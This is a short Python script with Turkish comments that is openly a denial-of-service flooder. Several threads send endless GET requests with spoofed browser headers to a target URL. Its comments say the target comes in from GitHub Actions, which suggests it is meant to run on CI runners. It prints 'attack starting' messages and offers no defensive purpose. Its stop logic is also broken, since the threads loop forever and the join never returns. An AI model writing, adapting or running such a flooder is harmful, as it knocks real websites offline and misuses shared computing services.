import requests
import threading
import time
import sys
import os

# Hedef URL'yi ortam değişkeninden alıyoruz (GitHub Actions'dan gelecek)
TARGET_URL = os.getenv('TARGET_URL', 'https://www.hedefsite.com')

# Kaç thread kullanacağımızı belirleyin (Bir runner'da CPU çekirdeği kadar thread açabiliriz)
# Örn: 4 çekirdekli bir makinede 4 thread açmak performans için iyidir.
NUM_THREADS = 4 

def send_request():
    """
    Tek bir thread tarafından çalıştırılacak istek fonksiyonu.
    """
    while True:
        try:
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            }
            # GET isteği gönderiyoruz. 
            # Timeout'u kısa tutuyoruz ki bağlantılar hızla açılsın ve kapansın.
            response = requests.get(TARGET_URL, headers=headers, timeout=2)
        except Exception:
            pass

def start_attack(duration_seconds):
    """
    Belirtilen süre boyunca thread'leri başlatır.
    """
    threads = []
    print(f"[+] Saldırı başlatılıyor: {TARGET_URL}")
    print(f"[+] Thread sayısı: {NUM_THREADS}")
    print(f"[+] Süre: {duration_seconds} saniye")

    for i in range(NUM_THREADS):
        t = threading.Thread(target=send_request)
        t.start()
        threads.append(t)

    # Belirtilen süre kadar bekle
    time.sleep(duration_seconds)

    # Thread'leri temizle (Zorla sonlandırmak yerine join ile beklemek daha temizdir)
    print("[+] Saldırı süresi doldu. Thread'ler durduruluyor...")
    for t in threads:
        t.join()

    print("[+] İşlem tamamlandı.")

if __name__ == "__main__":
    # Süreyi komut satırından al, yoksa varsayılan 60 saniye kullan
    duration = int(sys.argv[1]) if len(sys.argv) > 1 else 60
    start_attack(duration)